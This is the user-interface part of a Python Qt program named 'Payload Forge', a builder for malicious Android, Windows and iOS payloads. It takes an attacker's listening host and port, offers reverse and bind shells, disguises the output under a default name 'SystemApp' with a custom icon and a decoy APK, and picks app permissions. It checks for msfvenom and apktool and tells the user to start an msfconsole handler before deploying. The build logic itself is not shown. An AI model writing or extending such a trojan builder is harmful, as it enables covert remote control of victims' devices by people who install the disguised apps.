        central = QWidget(); self.setCentralWidget(central)
        root = QVBoxLayout(central); root.setContentsMargins(8, 8, 8, 8)

        header = QFrame()
        header.setStyleSheet("background:#050a05; border:1px solid #00ff41;")
        hl = QHBoxLayout(header); hl.setContentsMargins(12, 8, 12, 8)
        t = QLabel("PAYLOAD FORGE")
        t.setStyleSheet("color:#00ff41; font-size:20px; font-weight:bold;")
        hl.addWidget(t); hl.addStretch()
        self.top_status = QLabel("STATUS: IDLE")
        self.top_status.setStyleSheet("color:#00aa22; font-size:12px;")
        hl.addWidget(self.top_status)
        root.addWidget(header)

        splitter = QSplitter(Qt.Horizontal)
        root.addWidget(splitter, 1)

        left = QWidget(); ll = QVBoxLayout(left); ll.setContentsMargins(0,0,0,0)
        ll.addWidget(self._build_config())
        splitter.addWidget(left)

        right = QWidget(); rl = QVBoxLayout(right); rl.setContentsMargins(0,0,0,0)
        rl.addWidget(self._build_progress())
        rl.addWidget(self._build_log(), 1)
        splitter.addWidget(right)
        splitter.setSizes([540, 740])

        self.status_bar = QStatusBar(); self.setStatusBar(self.status_bar)
        self.status_bar.showMessage("Ready.")

    def _build_config(self):
        scroll = QScrollArea(); scroll.setWidgetResizable(True)
        c = QWidget(); lay = QVBoxLayout(c)

        g = QGroupBox("TARGET PLATFORM"); gl = QVBoxLayout(g)
        self.platform_combo = QComboBox()
        self.platform_combo.addItems(["android", "windows", "ios"])
        self.platform_combo.currentTextChanged.connect(self._on_platform)
        gl.addWidget(self.platform_combo); lay.addWidget(g)

        g = QGroupBox("PAYLOAD TYPE"); gl = QVBoxLayout(g)
        self.ptype_combo = QComboBox()
        self.ptype_combo.addItems(["reverse_tcp","bind_tcp","reverse_shell","bind_shell"])
        self.ptype_combo.currentTextChanged.connect(self._on_ptype)
        gl.addWidget(self.ptype_combo); lay.addWidget(g)

        g = QGroupBox("NETWORK"); gl = QGridLayout(g)
        gl.addWidget(QLabel("LHOST (attacker):"), 0, 0)
        self.lhost_edit = QLineEdit(); self.lhost_edit.setPlaceholderText("192.168.1.100")
        gl.addWidget(self.lhost_edit, 0, 1)
        gl.addWidget(QLabel("LPORT:"), 1, 0)
        self.lport_edit = QLineEdit("4444")
        gl.addWidget(self.lport_edit, 1, 1)
        gl.addWidget(QLabel("RHOST (bind):"), 2, 0)
        self.rhost_edit = QLineEdit(); self.rhost_edit.setEnabled(False)
        self.rhost_edit.setPlaceholderText("target IP (bind only)")
        gl.addWidget(self.rhost_edit, 2, 1)
        self.test_btn = QPushButton("TEST CONNECTION")
        self.test_btn.setObjectName("testBtn")
        self.test_btn.clicked.connect(self._test_connection)
        gl.addWidget(self.test_btn, 3, 0, 1, 2)
        lay.addWidget(g)

        g = QGroupBox("APP IDENTITY"); gl = QGridLayout(g)
        gl.addWidget(QLabel("App Name:"), 0, 0)
        self.name_edit = QLineEdit("SystemApp")
        gl.addWidget(self.name_edit, 0, 1)

        gl.addWidget(QLabel("Icon:"), 1, 0)
        row = QHBoxLayout()
        self.icon_edit = QLineEdit(); self.icon_edit.setPlaceholderText("optional")
        b = QPushButton("..."); b.setObjectName("browseBtn"); b.setFixedWidth(40)
        b.clicked.connect(self._pick_icon)
        row.addWidget(self.icon_edit); row.addWidget(b)
        w = QWidget(); w.setLayout(row); gl.addWidget(w, 1, 1)

        gl.addWidget(QLabel("Decoy APK:"), 2, 0)
        row = QHBoxLayout()
        self.decoy_edit = QLineEdit(); self.decoy_edit.setPlaceholderText("optional")
        b = QPushButton("..."); b.setObjectName("browseBtn"); b.setFixedWidth(40)
        b.clicked.connect(self._pick_decoy)
        row.addWidget(self.decoy_edit); row.addWidget(b)
        w = QWidget(); w.setLayout(row); gl.addWidget(w, 2, 1)

        gl.addWidget(QLabel("Output Dir:"), 3, 0)
        row = QHBoxLayout()
        self.out_edit = QLineEdit(str(Path.home()/"PayloadForge_Output"))
        b = QPushButton("..."); b.setObjectName("browseBtn"); b.setFixedWidth(40)
        b.clicked.connect(self._pick_output)
        row.addWidget(self.out_edit); row.addWidget(b)
        w = QWidget(); w.setLayout(row); gl.addWidget(w, 3, 1)
        lay.addWidget(g)

        g = QGroupBox("PERMISSIONS"); gl = QVBoxLayout(g)
        sa = QScrollArea(); sa.setWidgetResizable(True); sa.setFixedHeight(220)
        self.perm_container = QWidget()
        self.perm_layout = QGridLayout(self.perm_container)
        sa.setWidget(self.perm_container); gl.addWidget(sa)
        self._populate_perms("android")
        lay.addWidget(g)

        self.build_btn = QPushButton("BUILD PAYLOAD")
        self.build_btn.setObjectName("buildBtn")
        self.build_btn.clicked.connect(self._start_build)
        lay.addWidget(self.build_btn)

        scroll.setWidget(c); return scroll

    def _build_progress(self):
        g = QGroupBox("BUILD PROGRESS"); gl = QVBoxLayout(g)
        self.progress = QProgressBar(); self.progress.setValue(0)
        gl.addWidget(self.progress)
        self.cur_status = QLabel("Awaiting build...")
        self.cur_status.setStyleSheet("color:#00aa22; font-size:12px;")
        gl.addWidget(self.cur_status); return g

    def _build_log(self):
        g = QGroupBox("CONSOLE"); gl = QVBoxLayout(g)
        self.log = QTextEdit(); self.log.setReadOnly(True)
        gl.addWidget(self.log); return g

    def _populate_perms(self, platform):
        while self.perm_layout.count():
            it = self.perm_layout.takeAt(0)
            if it.widget(): it.widget().deleteLater()
        self.permission_vars.clear()
        keys = list(IOS_PRIVACY_KEYS.keys()) if platform == "ios" else list(ANDROID_PERMISSIONS.keys())
        r = c = 0
        for k in keys:
            cb = QCheckBox(k); self.permission_vars[k] = cb
            self.perm_layout.addWidget(cb, r, c)
            c += 1
            if c >= 2: c = 0; r += 1
        if platform == "android" and "INTERNET" in self.permission_vars:
            self.permission_vars["INTERNET"].setChecked(True)

    def _on_platform(self, p):
        self._populate_perms(p)
        if p == "ios":
            self.cur_status.setText("iOS: generates full Xcode project (build on macOS).")
        else:
            self.cur_status.setText(f"Configured for {p.upper()}.")

    def _on_ptype(self, t):
        is_bind = t.startswith("bind")
        self.rhost_edit.setEnabled(is_bind)
        self.lhost_edit.setEnabled(not is_bind)

    def _pick_icon(self):
        p, _ = QFileDialog.getOpenFileName(self, "Icon", "", "Images (*.png *.ico *.jpg)")
        if p: self.icon_edit.setText(p)

    def _pick_decoy(self):
        p, _ = QFileDialog.getOpenFileName(self, "Decoy APK", "", "APK (*.apk)")
        if p: self.decoy_edit.setText(p)

    def _pick_output(self):
        p = QFileDialog.getExistingDirectory(self, "Output dir", self.out_edit.text())
        if p: self.out_edit.setText(p)

    def _print_banner(self):
        self.log.append(f"<pre style='color:#00ff41;'>{BANNER}</pre>")

    def _log(self, msg, level="info"):
        colors = {"info":"#00ff41","success":"#00ff80","error":"#ff4060",
                  "cmd":"#00aaff","output":"#888888"}
        safe = msg.replace("&","&amp;").replace("<","&lt;").replace(">","&gt;")
        self.log.append(f"<span style='color:#006622;'>[{time.strftime('%H:%M:%S')}]</span> "
                        f"<span style='color:{colors.get(level,'#00ff41')};'>{safe}</span>")
        self.log.moveCursor(QTextCursor.End)

    def _check_deps(self):
        self._log("Dependency check:", "info")
        for t in ["msfvenom", "apktool", "apksigner", "keytool",
                  "x86_64-w64-mingw32-g++"]:
            ok = tool_exists(t)
            self._log(f"  {t:<35s} {'FOUND' if ok else 'missing'}",
                      "success" if ok else "output")
        self._log(f"  cryptography                {'FOUND' if CRYPTO_AVAILABLE else 'MISSING'}",
                  "success" if CRYPTO_AVAILABLE else "error")

    def _test_connection(self):
        try:
            lport = int(self.lport_edit.text().strip())
        except ValueError:
            QMessageBox.warning(self, "Invalid port", "LPORT must be a number."); return
        is_bind = self.ptype_combo.currentText().startswith("bind")

        if is_bind:
            rhost = self.rhost_edit.text().strip()
            if not is_valid_ip(rhost):
                QMessageBox.warning(self, "Invalid RHOST", "Enter a valid IP."); return
            self._log(f"[*] TCP connect test -> {rhost}:{lport}", "info")
            try:
                with socket.create_connection((rhost, lport), timeout=5):
                    self._log(f"[+] Reachable: {rhost}:{lport}", "success")
                    QMessageBox.information(self, "Reachable",
                                            f"TCP to {rhost}:{lport} succeeded.")
            except Exception as e:
                self._log(f"[!] Unreachable: {e}", "error")
                QMessageBox.warning(self, "Unreachable", f"Cannot reach {rhost}:{lport}\n{e}")
        else:
            lhost = self.lhost_edit.text().strip()
            if not is_valid_ip(lhost):
                QMessageBox.warning(self, "Invalid LHOST", "Enter a valid IP."); return
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            try:
                s.bind(("0.0.0.0", lport))
                self._log(f"[+] Port {lport} is free for listener.", "success")
                QMessageBox.information(self, "Port available",
                                        f"Port {lport} is free.\nStart msfconsole handler "
                                        f"on {lhost}:{lport} before deploying.")
            except OSError as e:
                self._log(f"[!] Port busy: {e}", "error")
                QMessageBox.warning(self, "Port busy", f"Port {lport} in use:\n{e}")
            finally:
                s.close()

    def _validate(self) -> Optional[PayloadSpec]:
        platform = self.platform_combo.currentText()
        ptype = self.ptype_combo.currentText()
        lhost = self.lhost_edit.text().strip()
        rhost = self.rhost_edit.text().strip()
        try:
            lport = int(self.lport_edit.text().strip())
            if not (1 <= lport <= 65535): raise ValueError
        except ValueError:
            QMessageBox.warning(self, "Invalid LPORT", "1-65535 required."); return None

        if ptype.startswith("reverse") and not is_valid_ip(lhost):
            QMessageBox.warning(self, "Invalid LHOST", "Reverse needs valid IP."); return None
        if ptype.startswith("bind") and not is_valid_ip(rhost):
            QMessageBox.warning(self, "Invalid RHOST", "Bind needs valid IP."); return None

        out = self.out_edit.text().strip()
        if not out:
            QMessageBox.warning(self, "Output", "Select an output directory."); return None
        Path(out).mkdir(parents=True, exist_ok=True)

        perms = [k for k, cb in self.permission_vars.items() if cb.isChecked()]
        return PayloadSpec(
            platform=platform, payload_type=ptype,
            lhost=lhost, lport=lport, rhost=rhost, permissions=perms,
            app_name=self.name_edit.text().strip() or "SystemApp",
            icon_path=self.icon_edit.text().strip(),
            decoy_apk=self.decoy_edit.text().strip(),
            output_dir=out
        )

    def _start_build(self):
        if self.worker and self.worker.isRunning(): return
        spec = self._validate()
        if not spec: return

        self.progress.setValue(0); self.log.clear(); self._print_banner()
        self.top_status.setText("STATUS: BUILDING")
        self.top_status.setStyleSheet("color:#ff4060; font-size:12px;")
        self.build_btn.setEnabled(False); self.test_btn.setEnabled(False)
        self.cur_status.setText("Building...")

        self.worker = BuildWorker(spec)
        self.worker.log_signal.connect(self._log)
        self.worker.progress_signal.connect(self.progress.setValue)
        self.worker.finished_signal.connect(self._on_finished)
        self.worker.start()

    @Slot(bool, str, str)
    def _on_finished(self, ok, artifact, summary):
        self.build_btn.setEnabled(True); self.test_btn.setEnabled(True)
        if ok:
            self.top_status.setText("STATUS: SUCCESS")
            self.top_status.setStyleSheet("color:#00ff41; font-size:12px;")
            self.cur_status.setText(f"OK {artifact}")
            QMessageBox.information(self, "Build successful",
                                    f"Artifact:\n{artifact}\n\n{summary}")
        else:
            self.top_status.setText("STATUS: FAILED")
            self.top_status.setStyleSheet("color:#ff4060; font-size:12px;")
            self.cur_status.setText("FAILED - see log")
            QMessageBox.warning(self, "Build failed",
                                f"Failed at:\n{summary}\n\nSee CONSOLE for details.")


def main():
    app = QApplication(sys.argv)
    app.setStyle("Fusion")
    w = PayloadForgeWindow(); w.show()
    sys.exit(app.exec())


if __name__ == "__main__":
    main()